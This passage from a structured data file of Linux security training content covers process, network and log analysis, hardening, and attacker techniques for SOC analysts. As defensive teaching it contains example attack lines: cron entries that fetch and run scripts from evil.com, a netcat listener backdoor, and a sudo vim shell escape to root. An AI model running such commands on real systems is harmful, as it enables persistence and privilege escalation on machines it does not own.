        "Resource anomaly: 99% CPU = cryptominer, massive I/O = ransomware",
        "Hidden processes: check /proc for processes not in ps output (rootkit)",
        "Orphans: Processes whose parent died — may indicate injection"
      ],
      realWorldExample: "Process list shows 'sshd' with PID 8842 running from /tmp/sshd. Real sshd runs from /usr/sbin/sshd. This is a fake sshd — likely a backdoor listening on an alternate port. Check: ls -la /proc/8842/exe to confirm the actual binary path.",
      whyItMatters: "Attackers name their tools to blend in. Your ability to distinguish fake processes from real ones depends on knowing what 'normal' looks like on Linux."
    },
    {
      topic: "Cron jobs as persistence mechanisms",
      definition: "Cron schedules commands to run at specified intervals. Attackers abuse cron for persistence: a cron job that downloads and executes their payload every 5 minutes ensures they regain access even if the initial backdoor is removed.",
      keyPoints: [
        "User crontabs: crontab -l -u <user>",
        "System cron: /etc/crontab, /etc/cron.d/, /etc/cron.daily/",
        "Hidden persistence: encoded payloads, curl/wget downloads",
        "AT jobs: One-time scheduled commands (/var/spool/at/)",
        "Anacron: Catches up on missed scheduled jobs after downtime"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Cron Persistence Detection',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  CRON JOB AUDIT                                            │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  ✅ root: 0 3 * * * /usr/bin/backup.sh   (nightly backup) │',
          '│  ✅ root: */15 * * * * /usr/bin/logrotate (log rotation)  │',
          '│  🔴 www:  */5 * * * * curl evil.com/x|bash (MALICIOUS!)   │',
          '│  🔴 root: @reboot /tmp/.x/persist         (PERSISTENCE!) │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Total cron jobs: 8 | Suspicious: 2                       │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Post-compromise cleanup: killed the backdoor, removed the binary. But missed the cron job: */5 * * * * wget -q evil.com/payload.sh -O /tmp/.x && bash /tmp/.x. Five minutes later, the attacker is back. Always check ALL cron sources.",
      whyItMatters: "Cron persistence is the most commonly missed finding during incident cleanup. If you remove the malware but not the cron job, the attacker returns within minutes.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1053.003 — Scheduled Task/Job: Cron" }
      ]
    },
    {
      topic: "Process signals and their security implications",
      definition: "Linux signals control process behavior: SIGTERM (15) requests graceful shutdown, SIGKILL (9) forces immediate termination, SIGHUP (1) triggers reload. In security operations, understanding signals matters for terminating malware, reloading security tool configs, and understanding attacker techniques.",
      keyPoints: [
        "SIGTERM (15): Graceful stop — process can catch and ignore it",
        "SIGKILL (9): Forced kill — cannot be caught or ignored",
        "SIGHUP (1): Hangup — often used to reload configuration",
        "SIGSTOP/SIGCONT: Pause/resume — used in debugging and malware analysis",
        "For malware: always use kill -9 (SIGKILL) — malware catches SIGTERM"
      ],
      realWorldExample: "You find a cryptominer. kill 4521 (SIGTERM) — process ignores it and keeps running. kill -9 4521 (SIGKILL) — process terminated. Malware is designed to catch SIGTERM; SIGKILL is the only reliable termination method.",
      whyItMatters: "Using the wrong signal means the malware keeps running. Using SIGKILL ensures immediate termination, but note: it doesn't trigger cleanup handlers, so temporary files may remain."
    },
    {
      topic: "Detecting cryptominers and backdoors via process analysis",
      definition: "Cryptominers and backdoors have distinctive process signatures: high CPU (miners), unusual network connections (C2), execution from temp directories, and kernel-mimicking names. Systematic process analysis using ps, top, and /proc reveals these artifacts.",
      keyPoints: [
        "Cryptominer indicators: 90%+ CPU, GPU usage, mining pool connections",
        "Backdoor indicators: Listening on unusual ports, connections to external IPs",
        "Common evasion: Kernel-like names, deleted binary (/proc/PID/exe → (deleted))",
        "/proc/PID/cmdline: Full command line used to start the process",
        "/proc/PID/fd/: Open file descriptors — reveals network connections"
      ],
      realWorldExample: "Alert: high CPU on database server. ps aux | sort -k3 -rn | head reveals 'xmrig' consuming 99% CPU. ls -la /proc/$(pgrep xmrig)/exe shows (deleted) — attacker removed the binary after execution. But /proc still reveals the full path and connections.",
      whyItMatters: "Process-based detection catches threats that file-based antivirus misses. Fileless malware and deleted-binary execution can only be detected through process analysis."
    }
  ],

  505: [
    {
      topic: "Network interfaces and IP configuration",
      definition: "Linux network interfaces connect servers to the network. Each interface can have multiple IP addresses across different subnets. Understanding interface configuration lets you determine a server's network position, identify unexpected interfaces (VPN tunnels, TAP devices), and verify network segmentation.",
      keyPoints: [
        "ip addr show: List all interfaces and IP addresses",
        "eth0/ens33: Physical network interfaces",
        "lo: Loopback (127.0.0.1) — internal communication only",
        "tun0/tap0: VPN tunnels — investigate if unexpected",
        "docker0/br-xxx: Container bridge networks",
        "Promiscuous mode: Interface capturing all traffic — sniffing indicator"
      ],
      realWorldExample: "Investigation reveals an unexpected tun0 interface with IP 10.8.0.2. This is an OpenVPN tunnel not in the change management system. An attacker established a persistent VPN backdoor to the corporate network.",
      whyItMatters: "Unexpected network interfaces indicate either attacker-created tunnels or unauthorized network changes. Both require immediate investigation.",
      operationalContext: {
        shiftRelevance: "Check interfaces during any network-related investigation",
        analystAction: "ip addr → identify all interfaces → flag unexpected entries → correlate with asset inventory",
        escalationTrigger: "Unexpected VPN tunnel or promiscuous mode interface = possible compromise"
      }
    },
    {
      topic: "Listening ports: netstat, ss — what's exposed?",
      definition: "Every listening port is a service waiting for connections — and a potential attack vector. ss -tlnp reveals all listening services, their binding address (localhost vs all interfaces), and the process behind each port. This is your server exposure audit.",
      keyPoints: [
        "ss -tlnp: TCP listening ports with process info",
        "ss -ulnp: UDP listening ports with process info",
        "0.0.0.0 binding: Exposed to ALL networks — investigate",
        "127.0.0.1 binding: Local only — generally safe",
        "Expected vs unexpected: compare against service manifest"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Port Exposure Assessment',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  LISTENING PORT AUDIT — PROD-WEB-03                        │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Port  │ Bind Addr  │ Process  │ Expected │ Risk          │',
          '│  22    │ 0.0.0.0    │ sshd     │ YES      │ Medium        │',
          '│  80    │ 0.0.0.0    │ nginx    │ YES      │ Low           │',
          '│  443   │ 0.0.0.0    │ nginx    │ YES      │ Low           │',
          '│  3306  │ 0.0.0.0    │ mysqld   │ NO!      │ 🔴 HIGH      │',
          '│  6379  │ 0.0.0.0    │ redis    │ NO!      │ 🔴 CRITICAL  │',
          '│  4444  │ 0.0.0.0    │ nc       │ NO!      │ 🔴 BACKDOOR  │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Expected: 3 | Found: 6 | ANOMALIES: 3                    │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "Production web server should expose ports 80, 443, and 22. ss -tlnp reveals port 4444 listening on 0.0.0.0 with process 'nc'. Netcat listening on all interfaces on a classic pentesting port = active backdoor.",
      whyItMatters: "You can't protect what you can't see. Port audits reveal the true attack surface of a server — often larger than documented.",
      frameworks: [
        { name: "CIS Benchmark", reference: "3.4 — Network Configuration" },
        { name: "MITRE ATT&CK", reference: "T1571 — Non-Standard Port" }
      ]
    },
    {
      topic: "iptables and nftables firewall fundamentals",
      definition: "iptables (and its successor nftables) is the Linux kernel firewall. It filters traffic based on rules organized in chains (INPUT, OUTPUT, FORWARD). Properly configured, it blocks unauthorized access. Misconfigured, it provides false security while leaving servers exposed.",
      keyPoints: [
        "iptables -L -n -v: List all rules with packet counts",
        "Chains: INPUT (incoming), OUTPUT (outgoing), FORWARD (routed)",
        "Default policy: ACCEPT (insecure) vs DROP (secure default)",
        "Rule order matters: first match wins",
        "Common mistake: allow-all rule above restrictive rules"
      ],
      realWorldExample: "Firewall audit: iptables -L shows default policy ACCEPT on INPUT chain with no deny rules. This means the firewall is effectively disabled — every port is accessible from every network. This is a critical finding.",
      whyItMatters: "A misconfigured firewall is worse than no firewall — it creates a false sense of security. Auditing firewall rules is essential for verifying actual protection."
    },
    {
      topic: "DNS resolution and /etc/hosts manipulation",
      definition: "Linux resolves domain names using /etc/hosts (local override), /etc/resolv.conf (DNS servers), and NSS configuration. Attackers manipulate /etc/hosts to redirect traffic, bypass security tools, or redirect updates to malicious servers.",
      keyPoints: [
        "/etc/hosts: Local DNS override — checked before DNS servers",
        "/etc/resolv.conf: Configured DNS servers",
        "Attacker technique: Add entries to redirect security update servers",
        "C2 technique: Use /etc/hosts to point domain to C2 IP",
        "Detection: Compare /etc/hosts against known-good baseline"
      ],
      realWorldExample: "Compromised server has entries in /etc/hosts: '185.220.101.45 updates.ubuntu.com'. All system updates are now redirected to attacker infrastructure. The server thinks it's updating from Ubuntu but receives malicious packages.",
      whyItMatters: "A tampered /etc/hosts can silently redirect any traffic on the system. It's a simple but effective attack technique that's easy to miss during investigations.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1565.001 — Data Manipulation: Stored Data" }
      ]
    },
    {
      topic: "Analyzing active network connections",
      definition: "Active connections show what a server is communicating with right now. ss -tnp displays established TCP connections with remote addresses, ports, and the owning process. This reveals legitimate traffic, C2 communications, and data exfiltration in progress.",
      keyPoints: [
        "ss -tnp: Active TCP connections with process info",
        "ESTABLISHED: Active bidirectional communication",
        "SYN-SENT: Outbound connection attempt (check destination)",
        "CLOSE-WAIT: Remote side closed — may indicate dropped C2",
        "Check destination IPs against threat intelligence"
      ],
      realWorldExample: "ss -tnp shows python3 process connected to 185.220.101.45:8443. Threat intel lookup: known Tor exit node. Python process running from /tmp connecting to a Tor node = confirmed C2 communication. Contain immediately.",
      whyItMatters: "Active connection analysis catches threats in real-time. Log-based detection shows what happened; connection analysis shows what's happening right now."
    },
    {
      topic: "Detecting reverse shells and C2 connections",
      definition: "Reverse shells connect FROM the victim TO the attacker, bypassing inbound firewall rules. Command and Control (C2) connections maintain persistent attacker access. Both appear as outbound connections to unusual destinations on unusual ports.",
      keyPoints: [
        "Reverse shell: Outbound connection carrying interactive shell",
        "Common ports: 4444, 8080, 8443, 443 (hiding in HTTPS)",
        "Tools: nc, bash, python, perl, php — all can create reverse shells",
        "Detection: Outbound connections from non-browser processes",
        "DNS tunneling: C2 over DNS queries — harder to detect"
      ],
      realWorldExample: "ss shows: bash process connected to 45.33.32.156:4444. bash should never make outbound network connections. This is a reverse shell — the attacker has interactive command access. Check /proc/PID/fd/ for the socket details.",
      whyItMatters: "Reverse shells bypass firewall rules because the connection is outbound. Traditional 'block inbound' firewalling doesn't help. You must monitor outbound connections.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1059 (Interpreter) + T1071 (Application Layer Protocol)" }
      ]
    },
    {
      topic: "Network segmentation verification",
      definition: "Network segmentation isolates systems into zones (DMZ, internal, database) to limit lateral movement. Verification confirms that segmentation rules are actually enforced — not just documented. A production database should NOT be reachable from the DMZ web server.",
      keyPoints: [
        "Verify with actual connection tests, not just firewall rule review",
        "Database servers should only accept connections from app servers",
        "Management networks should be isolated from production",
        "Container networks should be segmented per application",
        "Segmentation failures enable lateral movement after initial compromise"
      ],
      realWorldExample: "From compromised web server in DMZ, attacker can directly connect to database server on port 3306. Segmentation policy says DMZ→DB is blocked. Reality: firewall rule was never applied. Segmentation exists on paper only.",
      whyItMatters: "Segmentation is the primary control limiting blast radius after initial compromise. If segmentation is bypassed, a single compromised web server gives access to the entire network."
    }
  ],

  506: [
    {
      topic: "Syslog architecture: rsyslog, syslog-ng",
      definition: "Syslog is the standard Linux logging framework. rsyslog (default on most distros) and syslog-ng collect, process, and route log messages from system services, applications, and kernel. Understanding syslog architecture means understanding where evidence lives and how to access it.",
      keyPoints: [
        "Facility: Origin of message (auth, kern, mail, daemon, local0-7)",
        "Severity: emerg, alert, crit, err, warning, notice, info, debug",
        "Configuration: /etc/rsyslog.conf defines routing rules",
        "Remote logging: Forward to central SIEM via TCP/UDP 514",
        "Log files: /var/log/syslog, /var/log/messages, facility-specific files"
      ],
      realWorldExample: "Syslog configuration routes auth.* to /var/log/auth.log and forwards *.crit to the enterprise SIEM. When a critical kernel event occurs, it's simultaneously written locally and sent to SIEM for correlation. This dual-path ensures evidence survives even if the server is compromised.",
      whyItMatters: "If logs are only stored locally, an attacker with root access can delete them. Remote syslog forwarding preserves evidence even after server compromise.",
      frameworks: [
        { name: "CIS Benchmark", reference: "4.2 — Configure Logging" },
        { name: "NIST CSF", reference: "DE.CM — Security Continuous Monitoring" }
      ],
      operationalContext: {
        shiftRelevance: "SIEM data originates from syslog — understanding the source helps debug missing logs",
        analystAction: "Check rsyslog.conf → verify forwarding is active → ensure critical facilities are captured",
        escalationTrigger: "Syslog forwarding disabled = potential evidence destruction"
      }
    },
    {
      topic: "Journald and systemd journal",
      definition: "systemd-journald captures structured log data from all systemd services, kernel messages, and console output. Unlike syslog's flat text files, journald stores structured data that can be queried, filtered, and correlated efficiently using journalctl.",
      keyPoints: [
        "journalctl: Query the systemd journal",
        "journalctl -u sshd: Logs for a specific service",
        "journalctl --since '1 hour ago': Time-based filtering",
        "journalctl -p err: Filter by priority level",
        "journalctl _UID=1000: Filter by user ID",
        "Structured data: Searchable by unit, PID, user, priority"
      ],
      realWorldExample: "Investigating SSH anomalies: journalctl -u sshd --since '02:00' --until '04:00' | grep 'Failed' gives you exactly the SSH failures in the suspicious timeframe. No grep gymnastics on raw text — structured queries get answers faster.",
      whyItMatters: "Journald provides structured log querying that's faster and more precise than grep on flat files. Modern Linux forensics requires fluency in both traditional syslog and journalctl."
    },
    {
      topic: "Auth.log: authentication events",
      definition: "auth.log (Debian/Ubuntu) or /var/log/secure (RHEL/CentOS) records every authentication event: SSH logins (success and failure), sudo commands, su sessions, password changes, and PAM module activity. This is the single most important log file for security investigations.",
      keyPoints: [
        "SSH login success: 'Accepted password/publickey for user from IP'",
        "SSH login failure: 'Failed password for user from IP'",
        "Sudo command: 'user : TTY=pts/0 ; COMMAND=/path/to/command'",
        "su session: 'session opened for user root by admin'",
        "Brute force indicator: Many 'Failed password' from same IP"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Auth.log Investigation Patterns',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  AUTH.LOG PATTERN RECOGNITION                              │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  BRUTE FORCE:                                              │',
          '│    847x "Failed password" from 185.220.101.45              │',
          '│    1x  "Accepted password" from 185.220.101.45 ← BREACH  │',
          '│                                                             │',
          '│  PRIVILEGE ESCALATION:                                     │',
          '│    sudo: webuser : COMMAND=/usr/bin/vim /etc/shadow        │',
          '│    sudo: webuser : COMMAND=/bin/bash  ← SHELL ESCAPE      │',
          '│                                                             │',
          '│  PERSISTENCE:                                              │',
          '│    useradd[5521]: new user: name=backdoor, UID=0          │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "grep 'Failed password' /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -rn | head — instantly shows top attacking IPs by attempt count. 185.220.101.45: 847 attempts. Next step: grep 'Accepted.*185.220.101.45' to check if any succeeded.",
      whyItMatters: "auth.log is the first file you check in any investigation. It answers: who logged in, from where, how (password vs key), and what privileged commands were run. Master this file."
    },
    {
      topic: "Critical log files: /var/log/secure, kern.log, messages",
      definition: "Beyond auth.log, Linux maintains several critical log files for different subsystems. kern.log captures kernel events (hardware, drivers, security modules). messages or syslog captures general system events. Each provides unique investigative value.",
      keyPoints: [
        "/var/log/kern.log: Kernel messages — hardware, SELinux, firewall",
        "/var/log/syslog or messages: General system events",
        "/var/log/faillog: Failed login history (faillog command)",
        "/var/log/lastlog: Last login for each user (lastlog command)",
        "/var/log/wtmp: Login/logout records (last command)",
        "Application logs: /var/log/nginx/, /var/log/mysql/"
      ],
      realWorldExample: "kern.log shows: 'SELinux: denied write access to /etc/shadow by process httpd.' This means SELinux blocked a web server trying to write to the password file — confirmed attack attempt, successfully prevented by mandatory access controls.",
      whyItMatters: "Different attacks leave evidence in different logs. Kernel exploits show in kern.log, not auth.log. Web attacks show in application logs. Complete investigation requires checking ALL relevant sources."
    },
    {
      topic: "Log rotation and retention for compliance",
      definition: "logrotate manages log file size by rotating (archiving), compressing, and eventually deleting old logs. Retention settings must balance storage with compliance requirements. CERT-In and DPDP Act require log retention for investigation and audit support.",
      keyPoints: [
        "logrotate configuration: /etc/logrotate.conf, /etc/logrotate.d/",
        "Rotation: daily, weekly, monthly — controls archive frequency",
        "Retention: 'rotate 90' keeps 90 rotated copies",
        "Compression: compress/delaycompress saves disk space",
        "Compliance: CERT-In requires logs for incident investigation"
      ],
      realWorldExample: "Post-breach investigation needs logs from 3 weeks ago. logrotate is configured with 'rotate 7' — only 7 days retained. Evidence destroyed by routine housekeeping. Lesson: retention must align with investigation timeframes.",
      whyItMatters: "If logs are rotated away before an incident is detected, investigation is impossible. Retention policy directly impacts your ability to conduct forensics.",
      frameworks: [
        { name: "CERT-In 2022", reference: "Log retention for incident reporting" },
        { name: "CIS Benchmark", reference: "4.4 — Ensure logrotate is configured" }
      ]
    },
    {
      topic: "Grep, awk, sed — log parsing power tools",
      definition: "grep searches patterns, awk processes structured data, sed transforms text. Together, they're your log analysis toolkit — capable of extracting, counting, sorting, and correlating security events from millions of log lines in seconds.",
      keyPoints: [
        "grep 'pattern' file: Find lines matching a pattern",
        "grep -c: Count matches; grep -i: Case-insensitive; grep -v: Invert",
        "awk '{print $NF}': Print the last field (often IP or username)",
        "sort | uniq -c | sort -rn: Count unique occurrences, sort by frequency",
        "sed 's/old/new/g': Replace text — useful for log normalization"
      ],
      realWorldExample: "One-liner to find top attacking IPs:\ngrep 'Failed password' /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head -5\nResult: 847 185.220.101.45, 234 45.33.32.156, 89 10.0.1.55. Instant threat prioritization.",
      whyItMatters: "GUI log analysis tools aren't always available on production servers. grep/awk/sed work everywhere, instantly, on any Linux system. These are your universal investigation tools."
    },
    {
      topic: "Forwarding logs to SIEM (syslog to Sentinel/Splunk)",
      definition: "Enterprise security requires centralized log collection. Linux logs are forwarded from individual servers to the enterprise SIEM (Sentinel, Splunk, ELK) via syslog over TCP/UDP or specialized agents. This enables cross-system correlation and ensures evidence survives server compromise.",
      keyPoints: [
        "rsyslog forwarding: *.* @@siem.company.com:514 (TCP)",
        "Syslog agents: Splunk Universal Forwarder, Elastic Beats, AMA",
        "TLS encryption: Protect log data in transit",
        "CEF/Syslog formats: Standardized event formats for SIEM parsing",
        "Verification: Ensure forwarding is active and all sources are received"
      ],
      realWorldExample: "SIEM shows gap in logs from PROD-WEB-03 starting 02:30 — the exact time of suspected compromise. Investigation reveals the attacker modified rsyslog.conf to disable forwarding. Evidence: log forwarding was the first thing disabled after gaining root.",
      whyItMatters: "Centralized logging is the foundation of SOC operations. If a server doesn't forward logs, compromises on that server are invisible to the SOC. Every server must be verified as forwarding.",
      frameworks: [
        { name: "NIST CSF", reference: "DE.CM-1 — Networks monitored for security events" },
        { name: "ISO 27001", reference: "A.12.4 — Logging and Monitoring" }
      ]
    }
  ],

  507: [
    {
      topic: "CIS Linux Benchmarks — structured hardening",
      definition: "CIS (Center for Internet Security) Benchmarks provide a comprehensive, consensus-based hardening guide for Linux distributions. They cover filesystem configuration, service management, network settings, authentication, and logging — organized into scored recommendations that enterprises use for compliance.",
      keyPoints: [
        "Level 1: Basic security — minimal impact on functionality",
        "Level 2: Advanced security — may reduce functionality",
        "Categories: Filesystem, services, network, auth, logging, maintenance",
        "Scored vs unscored: Scored items are compliance requirements",
        "Distribution-specific: Ubuntu, RHEL, CentOS each have their own benchmark"
      ],
      realWorldExample: "Default Ubuntu 22.04 server scores 36% against CIS benchmark. After systematic hardening: 94%. The 58% improvement represents dozens of reduced attack vectors. Every percentage point closes a real exploitation path.",
      whyItMatters: "CIS benchmarks transform ad-hoc hardening into systematic, auditable security. Compliance teams require CIS benchmark reports for audits. SOC analysts use them to verify server security posture.",
      frameworks: [
        { name: "CIS Benchmark", reference: "Distribution-specific Linux benchmark" },
        { name: "NIST CSF", reference: "PR.IP — Protective Technology" }
      ],
      domainIntegration: {
        soc: "Hardened servers generate fewer alerts and resist attacks better",
        grc: "CIS benchmark compliance is auditable and reportable",
        iam: "Authentication hardening is a major CIS category",
        dataSecurity: "Filesystem permissions protect sensitive data"
      },
      operationalContext: {
        shiftRelevance: "Post-incident: verify server hardening against CIS baseline",
        analystAction: "Run CIS scan → identify gaps → prioritize by exploitability → remediate",
        escalationTrigger: "Production server failing critical CIS controls = risk acceptance required"
      }
    },
    {
      topic: "SSH hardening: key-based auth, disabling root login",
      definition: "SSH is the primary remote access protocol for Linux servers. A default SSH configuration allows root login with passwords — the most brute-forced target on the internet. Hardening SSH eliminates the most common attack vector against Linux systems.",
      keyPoints: [
        "PermitRootLogin no: Disable direct root login",
        "PasswordAuthentication no: Force key-based authentication",
        "MaxAuthTries 3: Limit failed attempts before disconnect",
        "AllowUsers/AllowGroups: Whitelist authorized users",
        "Port change: Non-standard port reduces automated scanning (not security)"
      ],
      realWorldExample: "Before hardening: 50,000 brute force attempts per day. After disabling password auth and root login: 0 successful brute force possible. Attackers need a valid SSH key — which they can only get through a different compromise vector.",
      whyItMatters: "SSH brute force is the #1 attack vector against internet-facing Linux servers. Hardening SSH eliminates this entire attack class."
    },
    {
      topic: "Disabling unnecessary services and daemons",
      definition: "Every running service is attack surface. Default Linux installations include services that most servers don't need: CUPS (printing), avahi (service discovery), rpcbind (NFS), and others. Each unnecessary service is a potential entry point that provides zero business value.",
      keyPoints: [
        "systemctl list-unit-files --type=service --state=enabled",
        "Common unnecessary: cups, avahi-daemon, rpcbind, bluetooth",
        "Disable: systemctl disable --now <service>",
        "Mask: systemctl mask <service> — prevents even manual start",
        "Principle: If a server doesn't need it, disable it"
      ],
      realWorldExample: "Production database server running CUPS (printing) and avahi (mDNS). Neither is needed. CUPS has had 15+ CVEs in the past 3 years. Disabling both reduces attack surface without any impact on database operations.",
      whyItMatters: "Attack surface reduction is the most effective preventive control. You can't exploit a service that isn't running."
    },
    {
      topic: "Kernel security parameters (sysctl)",
      definition: "The Linux kernel has configurable security parameters controlled via sysctl. These parameters control network behavior (IP forwarding, SYN cookies), memory protection (ASLR), and filesystem restrictions (symlink/hardlink protections). Proper configuration prevents entire classes of attacks.",
      keyPoints: [
        "net.ipv4.ip_forward=0: Disable packet forwarding (unless router)",
        "net.ipv4.tcp_syncookies=1: Protect against SYN flood attacks",
        "kernel.randomize_va_space=2: Full ASLR for memory protection",
        "fs.protected_symlinks=1: Prevent symlink attacks in world-writable dirs",
        "kernel.exec-shield=1: Prevent buffer overflow code execution"
      ],
      realWorldExample: "Server with ip_forward=1 can be used as a pivot point — attacker compromises this server and routes traffic through it to reach isolated network segments. Disabling forwarding prevents the server from becoming an attacker's network bridge.",
      whyItMatters: "Kernel parameters are defense-in-depth controls that prevent exploitation even when other controls fail. ASLR alone defeats many buffer overflow exploits."
    },
    {
      topic: "Disk encryption and secure boot",
      definition: "Disk encryption (LUKS) protects data at rest if physical media is stolen or a server is decommissioned without proper wiping. Secure Boot ensures only trusted software runs during system startup, preventing bootkit and rootkit installation.",
      keyPoints: [
        "LUKS: Linux Unified Key Setup — standard disk encryption",
        "Full disk vs partition encryption",
        "Secure Boot: UEFI feature verifying boot chain integrity",
        "dm-crypt: Kernel subsystem for disk encryption",
        "Compliance: Many regulations require encryption at rest"
      ],
      realWorldExample: "Decommissioned server's hard drives sold at auction. Without encryption: buyer recovers customer database with 50,000 PII records. With LUKS: buyer sees encrypted blocks — data unrecoverable. Encryption is the last line of defense.",
      whyItMatters: "Physical security failures happen. Servers are stolen, drives are lost, equipment is improperly decommissioned. Encryption ensures data remains protected regardless."
    },
    {
      topic: "Password policies and PAM configuration",
      definition: "PAM (Pluggable Authentication Modules) controls how Linux authenticates users. PAM configuration enforces password complexity, account lockout, MFA, and session restrictions. Weak PAM configuration = weak authentication = easy credential compromise.",
      keyPoints: [
        "pam_pwquality: Password complexity requirements (length, classes)",
        "pam_faillock: Account lockout after failed attempts",
        "pam_tally2: Legacy account lockout module",
        "Password aging: /etc/login.defs (PASS_MAX_DAYS, PASS_MIN_DAYS)",
        "Configuration: /etc/pam.d/ — per-service authentication rules"
      ],
      realWorldExample: "pam_faillock configured: deny=5, unlock_time=900. After 5 failed password attempts, account locks for 15 minutes. This stops brute force attacks that bypass SSH key requirements through local console access.",
      whyItMatters: "Password policies without enforcement are wishful thinking. PAM provides the actual enforcement mechanism for authentication security on Linux."
    },
    {
      topic: "Automated hardening with scripts",
      definition: "Manual hardening is error-prone and inconsistent. Automated hardening scripts (Ansible, shell scripts, or tools like Lynis) apply security configurations systematically, ensure consistency across servers, and provide audit evidence of compliance.",
      keyPoints: [
        "Lynis: Open-source security auditing tool for Linux",
        "Ansible: Automation platform for consistent configuration",
        "Shell scripts: Custom hardening for specific requirements",
        "Infrastructure as Code: Hardened base images for new servers",
        "Verification: Automated compliance checking after hardening"
      ],
      realWorldExample: "Ansible playbook hardens 50 servers in 10 minutes: disables root SSH, enforces key-based auth, configures firewall, enables auditd, applies sysctl parameters. Manual hardening of 50 servers would take a week and have inconsistencies.",
      whyItMatters: "Automation ensures every server is hardened identically. Manual hardening inevitably has gaps — one missed configuration on one server can be the entry point for a breach."
    }
  ],

  508: [
    {
      topic: "Initial access: SSH brute force, vulnerable services",
      definition: "Initial access is the attacker's first foothold on a Linux system. The most common methods: SSH brute force (guessing passwords), exploitation of vulnerable services (web apps, outdated software), and credential reuse from other breaches. Each leaves distinct evidence in logs.",
      keyPoints: [
        "SSH brute force: Hundreds of 'Failed password' entries in auth.log",
        "Vulnerable services: Exploit code in web server logs, unusual POST requests",
        "Credential reuse: Successful login with no prior failed attempts (stolen creds)",
        "Supply chain: Compromised packages or dependencies",
        "Detection: Monitor for unusual authentication patterns and service anomalies"
      ],
      realWorldExample: "auth.log: 2,341 'Failed password for root' from 185.220.101.45 over 28 minutes, then 'Accepted password for ubuntu'. Attack succeeded because 'ubuntu' had a weak password. Key-based auth would have prevented this entirely.",
      whyItMatters: "Understanding initial access methods tells you what to look for in the first minutes of an investigation. The faster you identify the entry point, the faster you can close it.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "TA0001 — Initial Access (T1110, T1190)" }
      ],
      operationalContext: {
        shiftRelevance: "Initial access determines the scope of the incident",
        analystAction: "Identify entry point → Close the hole → Assess blast radius",
        escalationTrigger: "Confirmed initial access via SSH = server compromise, escalate"
      }
    },
    {
      topic: "Privilege escalation: kernel exploits, SUID abuse, sudo misconfig",
      definition: "After initial access as a low-privilege user, attackers escalate to root using Linux-specific techniques: exploiting kernel vulnerabilities (DirtyPipe, DirtyCow), abusing SUID binaries, exploiting sudo misconfigurations, or leveraging writable system files.",
      keyPoints: [
        "Kernel exploits: DirtyPipe (CVE-2022-0847), DirtyCow (CVE-2016-5195)",
        "SUID abuse: GTFOBins lists exploitable SUID binaries",
        "Sudo misconfig: NOPASSWD on vim, find, python = instant root",
        "Writable files: /etc/passwd writable = add UID 0 account",
        "Capability abuse: Binaries with cap_setuid capability"
      ],
      realWorldExample: "Attacker lands as www-data. Runs: sudo -l → sees vim with NOPASSWD. Runs: sudo vim → :!/bin/bash → root shell. Total escalation time: 3 seconds. The sysadmin's 'harmless' vim permission was the fastest path to root.",
      whyItMatters: "Privilege escalation transforms a minor compromise into total server control. Detecting and preventing escalation is the critical barrier between 'incident' and 'catastrophe'.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "TA0004 — Privilege Escalation" }
      ]
    },
    {
      topic: "Persistence: cron jobs, systemd services, bashrc modification",
      definition: "Persistence ensures the attacker maintains access even after reboots, password changes, or partial cleanup. On Linux, common persistence mechanisms include cron jobs, systemd services, SSH authorized_keys, shell profile modifications, and kernel modules.",
      keyPoints: [
        "Cron: */5 * * * * download-and-execute payload",
        "Systemd: Custom .service file with Restart=always",
        "SSH keys: Added authorized_keys for password-less access",
        "Shell profiles: .bashrc/.profile modified to run commands on login",
        "Kernel modules: Rootkits loaded as kernel modules"
      ],
      realWorldExample: "Incident cleanup: removed backdoor binary, changed passwords, blocked attacker IP. Forgot to check cron. 5 minutes later, cron downloads a new backdoor. Complete cleanup requires checking ALL persistence locations.",
      whyItMatters: "Incomplete persistence removal means the attacker returns. Every cleanup must systematically check all persistence mechanisms — missing even one means the incident continues.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "TA0003 — Persistence (T1053, T1543, T1098)" }
      ]
    },
    {
      topic: "Defense evasion: log tampering, timestomping, rootkits",
      definition: "Sophisticated attackers cover their tracks by tampering with logs, modifying file timestamps, disabling security tools, and installing rootkits that hide processes and files from standard tools.",
      keyPoints: [
        "Log deletion: Clearing auth.log, syslog, bash_history",
        "Log editing: Removing specific lines mentioning attacker activity",
        "Timestomping: touch -t to modify file modification times",
        "History evasion: HISTFILE=/dev/null or history -c",
        "Rootkits: Kernel modules hiding processes, files, connections from ps/ls/ss"
      ],
      realWorldExample: "Investigation finds gaps in auth.log: entries jump from 02:31 to 04:15 with no entries in between. The attacker deleted 2 hours of logs. However, remote syslog to SIEM preserved the evidence. This is why centralized logging matters.",
      whyItMatters: "If you only investigate local logs, you see what the attacker wants you to see. Remote log collection, file integrity monitoring, and kernel-level detection defeat evasion techniques."
    },
    {
      topic: "Lateral movement: SSH key theft, credential reuse",
      definition: "Lateral movement spreads the compromise from one server to others. On Linux, attackers harvest SSH keys, steal credentials from config files, and abuse trust relationships between servers to move laterally across the infrastructure.",
      keyPoints: [
        "SSH key theft: Copy private keys from ~/.ssh/id_rsa",
        "Config files: Database passwords in application configs",
        "SSH agent forwarding: Hijack forwarded keys for onward access",
        "Known hosts: ~/.ssh/known_hosts reveals connected servers",
        "Bash history: Previous SSH commands show accessible servers"
      ],
